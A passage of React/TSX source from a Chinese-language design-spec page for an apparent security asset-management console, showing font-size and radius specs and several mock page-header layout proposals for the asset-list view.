                    <th className="py-2.5 px-4 whitespace-nowrap">组件类别</th>
                    <th className="py-2.5 px-4 whitespace-nowrap">容器外框圆角</th>
                    <th className="py-2.5 px-4 whitespace-nowrap">内部子控件 / 浮层圆角</th>
                    <th className="py-2.5 px-4 whitespace-nowrap">关键间距与尺寸基准</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-200/60 dark:divide-white/[0.055] text-[13px]">
                  {AEGIS_COMPONENT_RADIUS_MATRIX.map((row) => (
                    <tr
                      key={row.component}
                      className="hover:bg-slate-900/[0.02] dark:hover:bg-white/[0.03] transition-colors"
                    >
                      <td className="py-3 px-4 font-semibold text-slate-900 dark:text-slate-100 whitespace-nowrap align-top">
                        {row.component}
                      </td>
                      <td className="py-3 px-4 font-mono text-[11px] text-violet-700 dark:text-violet-300 leading-relaxed align-top">
                        {row.containerRadius}
                      </td>
                      <td className="py-3 px-4 font-mono text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed align-top">
                        {row.innerControlRadius}
                      </td>
                      <td className="py-3 px-4 text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed align-top tabular-nums">
                        {row.spacingRule}
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          </div>
          {/* 字号阶梯（--fs-*） */}
          <div className="rounded-2xl bg-white/82 dark:bg-slate-900/75 backdrop-blur-xl border border-slate-200/85 dark:border-white/[0.09] overflow-hidden">
            <div className="px-5 py-4 border-b border-slate-200/75 dark:border-white/[0.07] flex flex-wrap items-center justify-between gap-2">
              <h3 className="text-base font-semibold text-slate-900 dark:text-white font-display">
                字号阶梯（--fs-*）
              </h3>
              <span className="font-mono text-[11px] text-slate-400 dark:text-slate-500">
                Plus Jakarta Sans · DM Sans · JetBrains Mono · tabular-nums
              </span>
            </div>
            <div className="divide-y divide-slate-200/65 dark:divide-white/[0.06] px-5">
              {AEGIS_FONT_SIZE_SCALE.map((item) => (
                <div
                  key={item.varName}
                  className="py-4 flex items-baseline gap-4 sm:gap-6"
                >
                  <code className="w-24 sm:w-28 shrink-0 font-mono text-xs font-medium text-violet-600 dark:text-violet-400">
                    {item.varName}
                  </code>
                  <div
                    className={`min-w-0 flex-1 ${
                      item.isHeading
                        ? 'font-display font-semibold text-slate-900 dark:text-white tracking-tight'
                        : 'text-slate-700 dark:text-slate-200'
                    }`}
                    style={{ fontSize: `${item.px}px`, lineHeight: item.lineHeight }}
                  >
                    {item.usage}
                  </div>
                  <div className="shrink-0 flex items-center gap-3 font-mono text-xs tabular-nums">
                    <span className="hidden sm:inline text-slate-400 dark:text-slate-500">
                      {item.tailwind}
                    </span>
                    <span className="w-10 text-right text-slate-500 dark:text-slate-400">
                      {item.px}px
                    </span>
                  </div>
                </div>
              ))}
            </div>
            <div className="px-5 py-3 border-t border-slate-200/75 dark:border-white/[0.07] flex flex-wrap items-center justify-between gap-2 text-[11px] text-slate-500 dark:text-slate-400">
              <span>
                标题（15px–24px）优先使用 <code className="font-mono text-violet-700 dark:text-violet-300">font-display</code>；正文与表格默认 <code className="font-mono">13px</code>；指标、IP 与时间戳强制启用 <code className="font-mono">tabular-nums</code>。
              </span>
              <span className="font-mono text-slate-400 dark:text-slate-500">
                src/index.css :root
              </span>
            </div>
          </div>
        </section>
      )}

      {/* 00B. PAGE HEADER UNIFIED SPECS & PROPOSALS */}
      {showSection('page-header') && (
        <section className="space-y-5">
          <SectionHeading
            index="01-P"
            title="页面头部规范与多版样式方案（Page Header Proposals · 共 8 版）"
            description="针对左栏标题、主区页头与表格小标题「三块全是文字」的重复问题，新增 4 版去重减负方案（E–H）及 4 版基础排布方案（A–D）"
            pickedLabel={picks.pageHeader}
          />

          {/* 方案筛选与三块文字冗余诊断 */}
          <div className="rounded-2xl bg-white/85 dark:bg-[#172136]/80 border border-slate-200/85 dark:border-white/[0.08] p-5 space-y-4">
            <div className="flex flex-wrap items-center justify-between gap-3 border-b border-slate-200/70 dark:border-white/[0.07] pb-3">
              <div className="flex items-center gap-2">
                <PanelTop className="w-4 h-4 text-violet-600 dark:text-violet-400" />
                <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white font-display">
                  问题诊断：为什么页面顶部显得「三块全是文字」？
                </h3>
              </div>
              <AegisTabs
                variant="segmented"
                size="compact"
                value={headerGroupFilter}
                onChange={(v) => setHeaderGroupFilter(v as typeof headerGroupFilter)}
                items={[
                  { id: 'all', label: '全部 8 版' },
                  { id: 'declutter', label: '去重减负 E–H（新）' },
                  { id: 'baseline', label: '基础排布 A–D' },
                ]}
              />
            </div>

            <div className="grid grid-cols-1 lg:grid-cols-2 gap-3 text-xs">
              <div className="rounded-xl border border-rose-200/80 dark:border-rose-500/25 bg-rose-50/45 dark:bg-rose-500/[0.06] p-3.5 space-y-1.5">
                <div className="font-semibold text-rose-700 dark:text-rose-300">
                  当前痛点：3 块内容同时在「报名称 + 报数字」
                </div>
                <ul className="space-y-1 text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed">
                  <li>1. 左侧菜单已高亮「资产列表」并展示「资产测绘、台账与流量全景」</li>
                  <li>2. 主区页头再次重复「资产列表」+ 26 字功能说明</li>
                  <li>3. KPI 条之后，表格卡片内部又多一行「资产台账 共 49 项 · 高风险 1 台 · 端口 274 个」</li>
                </ul>
              </div>
              <div className="rounded-xl border border-emerald-200/80 dark:border-emerald-500/25 bg-emerald-50/45 dark:bg-emerald-500/[0.06] p-3.5 space-y-1.5">
                <div className="font-semibold text-emerald-700 dark:text-emerald-300">
                  减负思路：只保留 1 处位置锚点，把文字压缩 60%+
                </div>
                <ul className="space-y-1 text-[11px] text-slate-600 dark:text-slate-300 leading-relaxed">
                  <li>1. 去掉大段解释性副标题（左侧栏已有说明，主区不再写长句子）</li>
                  <li>2. 彻底取消表格卡片顶部的「资产台账 共XX项」重复小标题行</li>
                  <li>3. 让数字本身承担交互（如点击「高风险 1」直接筛选），首屏直接露出数据行</li>
                </ul>
              </div>
            </div>
          </div>

          {/* ================= 去重减负版 E ~ H ================= */}
          {headerGroupFilter !== 'baseline' && (
            <div className="space-y-5">
              {/* 样式 E：纯净无副标题 + 取消表格重复小标题 */}
              <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
                <VariantHeader
                  name="样式 E · 极简去副标题 + 删掉表头冗余行（Zero-Subtitle Clean Slate）"
                  subtitle="最稳妥的减负方案：页头只留「标题 + 1 个轻量总数」并删掉解释句子，同时移除下方表格卡片里的「资产台账 共XX项」重复行"
                  selected={picks.pageHeader.startsWith('样式 E')}
                  onPick={() => {
                    setPicks((p) => ({ ...p, pageHeader: '样式 E · 极简去副标题 + 删掉表头冗余行' }));
                    pushToast('capsule', 'success', '已记录页面头部偏好：样式 E（极简去副标题）');
                  }}
                />

                {/* 完整顶部上下文示意（模拟左栏已存在时主区实际视觉） */}
                <div className="rounded-xl border border-slate-200/85 dark:border-white/[0.08] bg-slate-50/60 dark:bg-slate-950/40 p-4 space-y-3">
                  <div className="flex items-center justify-between text-[11px] text-slate-400 dark:text-slate-500">
                    <span>主区完整顶部示意（左侧栏已高亮「资产列表」，主区砍掉 2 处冗余文字）</span>
                    <span className="font-mono">节省纵向 ~56px · 保留简洁 KPI 条</span>
                  </div>

                  {/* 第1块：超净页头（无副标题长句） */}
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-2.5 border-b border-slate-200/80 dark:border-slate-800">
                    <div className="flex items-baseline gap-2.5 min-w-0">
                      <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                        资产列表
                      </h4>
                      <span className="text-xs text-slate-400 dark:text-slate-500 font-mono tabular-nums">
                        49
                      </span>
                    </div>
                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                        新增资产
                      </AegisButton>
                      <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                        资产发现
                      </AegisButton>
                      <div className="relative inline-flex">
                        <AegisButton
                          variant={headerPreviewMoreE ? 'subtle' : 'default'}
                          aria-expanded={headerPreviewMoreE}
                          leftIcon={<MoreHorizontal className="w-3.5 h-3.5" />}
                          onClick={() => setHeaderPreviewMoreE((v) => !v)}
                        >
                          更多
                        </AegisButton>
                        {headerPreviewMoreE && (
                          <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-48 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                            {['僵尸资产 (9)', 'AGENT 安装', '字段管理 (4)', '批量导出'].map((label) => (
                              <button
                                key={label}
                                type="button"
                                onClick={() => {
                                  setHeaderPreviewMoreE(false);
                                  pushToast('capsule', 'info', `触发操作：${label}`);
                                }}
                                className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                              >
                                {label}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    </div>
                  </div>

                  {/* 第2块：精简单行 KPI（无括号辅助长句） */}
                  <div className="rounded-xl bg-white/90 dark:bg-[#161F33]/85 border border-slate-200/80 dark:border-white/[0.07] px-4 py-2.5 flex flex-wrap items-center gap-x-6 gap-y-2 text-xs">
                    <div className="flex items-center gap-2">
                      <Server className="w-3.5 h-3.5 text-violet-500" />
                      <span className="text-slate-500 dark:text-slate-400">资产总数</span>
                      <span className="font-semibold text-slate-900 dark:text-white font-mono tabular-nums">49</span>
                    </div>
                    <span className="h-3.5 w-px bg-slate-200 dark:bg-slate-700" />
                    <div className="flex items-center gap-2">
                      <ShieldAlert className="w-3.5 h-3.5 text-rose-500" />
                      <span className="text-slate-500 dark:text-slate-400">高风险</span>
                      <span className="font-semibold text-rose-600 dark:text-rose-400 font-mono tabular-nums">1</span>
                    </div>
                    <span className="h-3.5 w-px bg-slate-200 dark:bg-slate-700" />
                    <div className="flex items-center gap-2">
                      <Radar className="w-3.5 h-3.5 text-amber-500" />
                      <span className="text-slate-500 dark:text-slate-400">公网暴露端口</span>
                      <span className="font-semibold text-amber-600 dark:text-amber-400 font-mono tabular-nums">2 / 274</span>
                    </div>
                    <span className="h-3.5 w-px bg-slate-200 dark:bg-slate-700" />
                    <div className="flex items-center gap-2">
                      <ShieldCheck className="w-3.5 h-3.5 text-emerald-500" />
                      <span className="text-slate-500 dark:text-slate-400">Agent 在线</span>
                      <span className="font-semibold text-emerald-600 dark:text-emerald-400 font-mono tabular-nums">30</span>
                    </div>
                  </div>

                  {/* 第3块：直接就是筛选栏 + 表格（彻底删掉了「资产台账 共 49 项...」那行文字！） */}
                  <div className="rounded-xl bg-white/95 dark:bg-[#161F33]/90 border border-slate-200/80 dark:border-white/[0.07] overflow-hidden">
                    <div className="px-3.5 py-2.5 border-b border-slate-200/75 dark:border-white/[0.06] flex flex-wrap items-center gap-2">
                      <AegisTabs
                        variant="segmented"
                        size="compact"
                        value="all"
                        onChange={() => {}}
                        items={[
                          { id: 'all', label: '全部等级' },
                          { id: 'core', label: '核心' },
                          { id: 'important', label: '重要' },
                        ]}
                      />
                      <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-[11px] text-slate-500 dark:text-slate-400">
                        全部安全域 ▾
                      </span>
                      <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-[11px] text-slate-500 dark:text-slate-400">
                        全部操作系统 ▾
                      </span>
                      <span className="ml-auto text-[11px] text-emerald-600 dark:text-emerald-400">
                        已移除冗余「资产台账 共 49 项…」行
                      </span>
                    </div>
                    <div className="px-3.5 py-2 bg-slate-50/70 dark:bg-white/[0.02] text-[11px] text-slate-400 dark:text-slate-500 grid grid-cols-5 gap-2">
                      <span>资产 IP</span>
                      <span>资产名称</span>
                      <span>风险值</span>
                      <span>开放端口</span>
                      <span>安全域</span>
                    </div>
                  </div>
                </div>
              </div>

              {/* 样式 F：标题与关键指标二合一单行 */}
              <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
                <VariantHeader
                  name="样式 F · 标题指标二合一通栏（Merged Header + Inline KPIs）"
                  subtitle="把「页面标题 + 核心数字 + 右侧按钮」合并成唯一一行，直接省掉独立 KPI 条和表格小标题两层结构，顶部只剩 1 条通栏 + 筛选栏"
                  selected={picks.pageHeader.startsWith('样式 F')}
                  onPick={() => {
                    setPicks((p) => ({ ...p, pageHeader: '样式 F · 标题指标二合一通栏（省去独立KPI条与表头标题）' }));
                    pushToast('capsule', 'success', '已记录页面头部偏好：样式 F（标题指标二合一）');
                  }}
                />

                <div className="rounded-xl border border-slate-200/85 dark:border-white/[0.08] bg-slate-50/60 dark:bg-slate-950/40 p-4 space-y-3">
                  <div className="flex items-center justify-between text-[11px] text-slate-400 dark:text-slate-500">
                    <span>将原 3 块文字信息压缩进同一条 Header · 纵向节省 ~96px</span>
                    <span className="font-mono">2 层顶部结构（融合头 + 表格筛选）</span>
                  </div>

                  {/* 唯一一行融合页头 */}
                  <div className="flex flex-wrap items-center justify-between gap-3 pb-3 border-b border-slate-200/80 dark:border-slate-800">
                    <div className="flex flex-wrap items-center gap-x-4 gap-y-1.5 min-w-0">
                      <h4 className="text-xl font-semibold tracking-tight text-slate-900 dark:text-white font-display whitespace-nowrap">
                        资产列表
                      </h4>
                      <span className="hidden sm:inline-block h-4 w-px bg-slate-200 dark:bg-slate-700" />
                      <div className="flex flex-wrap items-center gap-x-4 gap-y-1 text-xs text-slate-500 dark:text-slate-400">
                        <span>
                          纳管 <strong className="font-semibold text-slate-900 dark:text-white font-mono tabular-nums">49</strong>
                        </span>
                        <span>
                          高风险 <strong className="font-semibold text-rose-600 dark:text-rose-400 font-mono tabular-nums">1</strong>
                        </span>
                        <span>
                          暴露端口 <strong className="font-semibold text-amber-600 dark:text-amber-400 font-mono tabular-nums">2</strong>
                          <span className="text-slate-400 font-mono tabular-nums"> / 274</span>
                        </span>
                        <span>
                          Agent 在线 <strong className="font-semibold text-emerald-600 dark:text-emerald-400 font-mono tabular-nums">30</strong>
                        </span>
                      </div>
                    </div>

                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                        新增
                      </AegisButton>
                      <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                        资产发现
                      </AegisButton>
                      <div className="relative inline-flex">
                        <AegisIconButton
                          label="更多操作"
                          onClick={() => setHeaderPreviewMoreF((v) => !v)}
                        >
                          <MoreHorizontal className="w-4 h-4" />
                        </AegisIconButton>
                        {headerPreviewMoreF && (
                          <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-44 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                            {['僵尸资产 (9)', 'AGENT 安装', '字段管理 (4)', '导出台账'].map((label) => (
                              <button
                                key={label}
                                type="button"
                                onClick={() => {
                                  setHeaderPreviewMoreF(false);
                                  pushToast('capsule', 'info', `触发操作：${label}`);
                                }}
                                className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                              >
                                {label}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    </div>
                  </div>

                  {/* 直接接筛选 + 表格 */}
                  <div className="rounded-xl bg-white/95 dark:bg-[#161F33]/90 border border-slate-200/80 dark:border-white/[0.07] overflow-hidden">
                    <div className="px-3.5 py-2.5 border-b border-slate-200/75 dark:border-white/[0.06] flex flex-wrap items-center justify-between gap-2">
                      <div className="flex flex-wrap items-center gap-2">
                        <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-[11px] text-slate-600 dark:text-slate-300">
                          全部等级 ▾
                        </span>
                        <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-[11px] text-slate-600 dark:text-slate-300">
                          全部安全域 ▾
                        </span>
                        <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-[11px] text-slate-600 dark:text-slate-300">
                          全部 Agent 状态 ▾
                        </span>
                      </div>
                      <div className="w-48">
                        <AegisInput placeholder="搜索 IP / 主机名..." prefixIcon={<Search className="w-3.5 h-3.5" />} className="text-xs" />
                      </div>
                    </div>
                    <div className="px-3.5 py-2 bg-slate-50/70 dark:bg-white/[0.02] text-[11px] text-slate-400 dark:text-slate-500 grid grid-cols-5 gap-2">
                      <span>资产 IP</span>
                      <span>资产名称</span>
                      <span>风险值</span>
                      <span>开放端口</span>
                      <span>安全域</span>
                    </div>
                  </div>
                </div>
              </div>

              {/* 样式 G：轻量面包屑 + 可点击分面指标 */}
              <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
                <VariantHeader
                  name="样式 G · 轻量面包屑 + 可点击分面（Breadcrumb + Interactive Facets）"
                  subtitle="用低存在感面包屑取代重复的大标题与长句，把数字变成「可直接点选过滤的视图 Tab」，彻底告别静态纯文字堆积"
                  selected={picks.pageHeader.startsWith('样式 G')}
                  onPick={() => {
                    setPicks((p) => ({ ...p, pageHeader: '样式 G · 轻量面包屑 + 可点击分面 Tab' }));
                    pushToast('capsule', 'success', '已记录页面头部偏好：样式 G（面包屑 + 可点击分面）');
                  }}
                />

                <div className="rounded-xl border border-slate-200/85 dark:border-white/[0.08] bg-slate-50/60 dark:bg-slate-950/40 p-4 space-y-3">
                  {/* 第1行：极轻面包屑 + 操作按钮 */}
                  <div className="flex flex-wrap items-center justify-between gap-3">
                    <nav className="flex items-center gap-1.5 text-xs text-slate-400 dark:text-slate-500">
                      <span>资产</span>
                      <ChevronRight className="w-3.5 h-3.5 opacity-60" />
                      <span className="font-semibold text-[15px] text-slate-900 dark:text-white font-display">
                        资产列表
                      </span>
                    </nav>
                    <div className="flex items-center gap-2 shrink-0">
                      <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                        新增资产
                      </AegisButton>
                      <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                        资产发现
                      </AegisButton>
                      <div className="relative inline-flex">
                        <AegisButton
                          variant={headerPreviewMoreG ? 'subtle' : 'default'}
                          aria-expanded={headerPreviewMoreG}
                          leftIcon={<MoreHorizontal className="w-3.5 h-3.5" />}
                          onClick={() => setHeaderPreviewMoreG((v) => !v)}
                        >
                          更多
                        </AegisButton>
                        {headerPreviewMoreG && (
                          <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-44 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                            {['AGENT 安装', '字段管理 (4)', '批量编辑', '导出台账'].map((label) => (
                              <button
                                key={label}
                                type="button"
                                onClick={() => {
                                  setHeaderPreviewMoreG(false);
                                  pushToast('capsule', 'info', `触发操作：${label}`);
                                }}
                                className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                              >
                                {label}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    </div>
                  </div>

                  {/* 第2块：数字不再只读展示，直接做成可点选的表格分面 Tab */}
                  <div className="rounded-xl bg-white/95 dark:bg-[#161F33]/90 border border-slate-200/80 dark:border-white/[0.07] overflow-hidden">
                    <div className="px-3.5 py-2.5 border-b border-slate-200/75 dark:border-white/[0.06] flex flex-wrap items-center justify-between gap-2">
                      <AegisTabs
                        variant="segmented"
                        size="compact"
                        value={headerPreviewFacetG}
                        onChange={(v) => setHeaderPreviewFacetG(v as typeof headerPreviewFacetG)}
                        items={[
                          { id: 'all', label: '全部资产', count: 49 },
                          { id: 'high', label: '高风险', count: 1 },
                          { id: 'zombie', label: '僵尸资产', count: 9 },
                          { id: 'uninstalled', label: '未装 Agent', count: 13 },
                        ]}
                      />
                      <div className="flex items-center gap-2 text-[11px]">
                        <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-300">
                          全部安全域 ▾
                        </span>
                        <span className="h-7 px-2.5 inline-flex items-center rounded-lg border border-slate-200 dark:border-slate-700 text-slate-600 dark:text-slate-300">
                          操作系统 ▾
                        </span>
                      </div>
                    </div>
                    <div className="px-3.5 py-2 bg-slate-50/70 dark:bg-white/[0.02] text-[11px] text-slate-400 dark:text-slate-500 grid grid-cols-5 gap-2">
                      <span>资产 IP</span>
                      <span>资产名称</span>
                      <span>风险值</span>
                      <span>开放端口</span>
                      <span>安全域</span>
                    </div>
                  </div>
                </div>
              </div>

              {/* 样式 H：无页头一体化工具栏 */}
              <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
                <VariantHeader
                  name="样式 H · 无页头一体化工具栏（Headerless Action Bar · 最极限瘦身）"
                  subtitle="因为左侧导航栏已常驻高亮「资产列表」，主区直接省去标题行——以一条集成了「可点击状态摘要 + 搜索 + 操作」的磨砂工具栏开场，屏效最高"
                  selected={picks.pageHeader.startsWith('样式 H')}
                  onPick={() => {
                    setPicks((p) => ({ ...p, pageHeader: '样式 H · 无页头一体化工具栏（直接进数据工作区）' }));
                    pushToast('capsule', 'success', '已记录页面头部偏好：样式 H（无页头一体化工具栏）');
                  }}
                />

                <div className="rounded-xl border border-slate-200/85 dark:border-white/[0.08] bg-slate-50/60 dark:bg-slate-950/40 p-4 space-y-3">
                  <div className="flex items-center justify-between text-[11px] text-slate-400 dark:text-slate-500">
                    <span>主区 0 行标题废话 · 直接从可点击统计 + 搜索 + 按钮开场</span>
                    <span className="font-mono">节省纵向 ~115px</span>
                  </div>

                  {/* 单一通栏工具条 */}
                  <div className="rounded-2xl bg-white/95 dark:bg-[#161F33]/90 backdrop-blur-xl border border-slate-200/90 dark:border-white/[0.08] px-3.5 py-2.5 flex flex-wrap items-center justify-between gap-3">
                    <div className="flex flex-wrap items-center gap-1.5">
                      {[
                        { id: 'all' as const, label: '全部', value: '49', tone: 'text-slate-900 dark:text-white' },
                        { id: 'high' as const, label: '高风险', value: '1', tone: 'text-rose-600 dark:text-rose-400' },
                        { id: 'exposed' as const, label: '公网暴露', value: '2', tone: 'text-amber-600 dark:text-amber-400' },
                        { id: 'zombie' as const, label: '僵尸', value: '9', tone: 'text-violet-600 dark:text-violet-300' },
                      ].map((metric) => {
                        const active = headerPreviewFacetH === metric.id;
                        return (
                          <button
                            key={metric.id}
                            type="button"
                            onClick={() => setHeaderPreviewFacetH(metric.id)}
                            className={`h-8 px-3 rounded-xl text-xs inline-flex items-center gap-1.5 transition-all cursor-pointer ${
                              active
                                ? 'bg-violet-500/12 dark:bg-violet-500/20 text-violet-700 dark:text-violet-200 ring-1 ring-violet-500/30 font-medium'
                                : 'text-slate-500 dark:text-slate-400 hover:bg-slate-100 dark:hover:bg-white/[0.06]'
                            }`}
                          >
                            <span>{metric.label}</span>
                            <span className={`font-mono tabular-nums font-semibold ${active ? '' : metric.tone}`}>
                              {metric.value}
                            </span>
                          </button>
                        );
                      })}
                    </div>

                    <div className="flex flex-wrap items-center gap-2 shrink-0">
                      <div className="w-44">
                        <AegisInput placeholder="搜索 IP / 主机..." prefixIcon={<Search className="w-3.5 h-3.5" />} className="text-xs" />
                      </div>
                      <AegisButton variant="default" leftIcon={<Plus className="w-3.5 h-3.5" />}>
                        新增
                      </AegisButton>
                      <AegisButton variant="primary" leftIcon={<Network className="w-3.5 h-3.5" />}>
                        资产发现
                      </AegisButton>
                      <div className="relative inline-flex">
                        <AegisIconButton
                          label="更多操作"
                          onClick={() => setHeaderPreviewMoreH((v) => !v)}
                        >
                          <MoreHorizontal className="w-4 h-4" />
                        </AegisIconButton>
                        {headerPreviewMoreH && (
                          <div className="absolute right-0 top-[calc(100%+6px)] z-30 w-44 rounded-2xl border border-slate-200/90 dark:border-white/[0.12] bg-white/95 dark:bg-[#131C30]/96 backdrop-blur-2xl shadow-[0_18px_40px_-12px_rgba(15,23,42,0.2)] p-1.5 space-y-0.5 text-xs">
                            {['AGENT 安装', '字段管理 (4)', '安全域筛选', '导出 CSV'].map((label) => (
                              <button
                                key={label}
                                type="button"
                                onClick={() => {
                                  setHeaderPreviewMoreH(false);
                                  pushToast('capsule', 'info', `触发操作：${label}`);
                                }}
                                className="w-full text-left px-3 py-2 rounded-xl text-slate-700 dark:text-slate-200 hover:bg-violet-500/[0.08] dark:hover:bg-white/[0.07] transition-colors cursor-pointer"
                              >
                                {label}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    </div>
                  </div>

                  {/* 直接露出表头与数据 */}
                  <div className="rounded-xl bg-white/95 dark:bg-[#161F33]/90 border border-slate-200/80 dark:border-white/[0.07] overflow-hidden">
                    <div className="px-3.5 py-2.5 bg-slate-50/70 dark:bg-white/[0.02] text-[11px] text-slate-400 dark:text-slate-500 grid grid-cols-5 gap-2">
                      <span>资产 IP</span>
                      <span>资产名称</span>
                      <span>风险值</span>
                      <span>开放端口</span>
                      <span>安全域</span>
                    </div>
                    <div className="px-3.5 py-2 text-xs text-slate-700 dark:text-slate-200 grid grid-cols-5 gap-2 border-t border-slate-100 dark:border-white/[0.04] font-mono tabular-nums">
                      <span>47.104.88.5</span>
                      <span className="font-sans">vpn-concentrator</span>
                      <span className="text-rose-600 dark:text-rose-400 font-semibold">70 高风险</span>
                      <span>5 个</span>
                      <span>47.104.88.0/24</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          )}

          {/* ================= 基础排布版 A ~ D ================= */}
          {headerGroupFilter !== 'declutter' && (
            <div className="space-y-5">
              {/* 统一基准规则摘要 */}
              <div className="rounded-2xl bg-white/80 dark:bg-[#172136]/75 border border-slate-200/85 dark:border-white/[0.08] p-5 space-y-4">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-slate-200/70 dark:border-white/[0.07] pb-3">
                  <div className="flex items-center gap-2">
                    <PanelTop className="w-4 h-4 text-violet-600 dark:text-violet-400" />
                    <h3 className="text-[15px] font-semibold text-slate-900 dark:text-white font-display">
                      统一基准约定（A–D 基础排布方案）
                    </h3>
                  </div>
                  <span className="text-[11px] font-mono text-slate-400 dark:text-slate-500">
                    仅在组件规范中预览 · 选定后统一切换全站
                  </span>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-2 xl:grid-cols-4 gap-3 text-xs">
                  <div className="rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/75 dark:border-white/[0.07] p-3.5 space-y-1">
                    <div className="font-semibold text-slate-900 dark:text-white">
                      1. 标题与间距标尺
                    </div>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                      标题统一 <code className="font-mono text-violet-600 dark:text-violet-300">20px</code>（<code className="font-mono">text-xl</code>），描述 <code className="font-mono text-violet-600 dark:text-violet-300">12px</code>（<code className="font-mono">text-xs</code>），头部下边距固定 <code className="font-mono text-violet-600 dark:text-violet-300">pb-3 (12px)</code>，与下方内容区保持 <code className="font-mono">12–16px</code> 间距。
                    </p>
                  </div>
                  <div className="rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/75 dark:border-white/[0.07] p-3.5 space-y-1">
                    <div className="font-semibold text-slate-900 dark:text-white">
                      2. 控件高度严格对齐
                    </div>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                      右侧按钮、分段 Tab、筛选入口统一采用 <code className="font-mono text-violet-600 dark:text-violet-300">h-8 (32px)</code>（紧凑表格工具条可选 <code className="font-mono">26px</code>），禁止同一页头混用 26px / 32px / 42px 高度。
                    </p>
                  </div>
                  <div className="rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/75 dark:border-white/[0.07] p-3.5 space-y-1">
                    <div className="font-semibold text-slate-900 dark:text-white">
                      3. 横排 vs 竖排统一原则
                    </div>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                      全站统一选定一种排布：高密度业务台账首选<strong>横排</strong>（省纵向空间）；说明偏长或表单配置页可用<strong>竖排</strong>（防副标题被长操作区挤压截断）。
                    </p>
                  </div>
                  <div className="rounded-xl bg-slate-50/85 dark:bg-white/[0.03] border border-slate-200/75 dark:border-white/[0.07] p-3.5 space-y-1">
                    <div className="font-semibold text-slate-900 dark:text-white">
                      4. 操作按钮过多收纳规则
                    </div>
                    <p className="text-[11px] text-slate-500 dark:text-slate-400 leading-relaxed">
                      页头最多外露 <strong>1 个主按钮 + 1~2 个高频次按钮</strong>；第 4 个及以上的辅助、批量、管理类动作统一收纳进 <code className="font-mono text-violet-600 dark:text-violet-300">更多 ▾</code> 菜单或拆分按钮。
                    </p>
                  </div>
                </div>
              </div>

              {/* 样式 A：极简单行横排 */}
              <div className="rounded-2xl bg-white/75 dark:bg-slate-900/65 border border-slate-200/80 dark:border-white/10 p-5 space-y-4">
            <VariantHeader
              name="样式 A · 极简单行横排（Compact Inline Bar）"
              subtitle="标题与描述同行 baseline 对齐 · pb-3 底线 · 高度最省，最契合资产/漏洞/告警等高密度数据列表页"
              selected={picks.pageHeader.startsWith('样式 A')}
              onPick={() => {
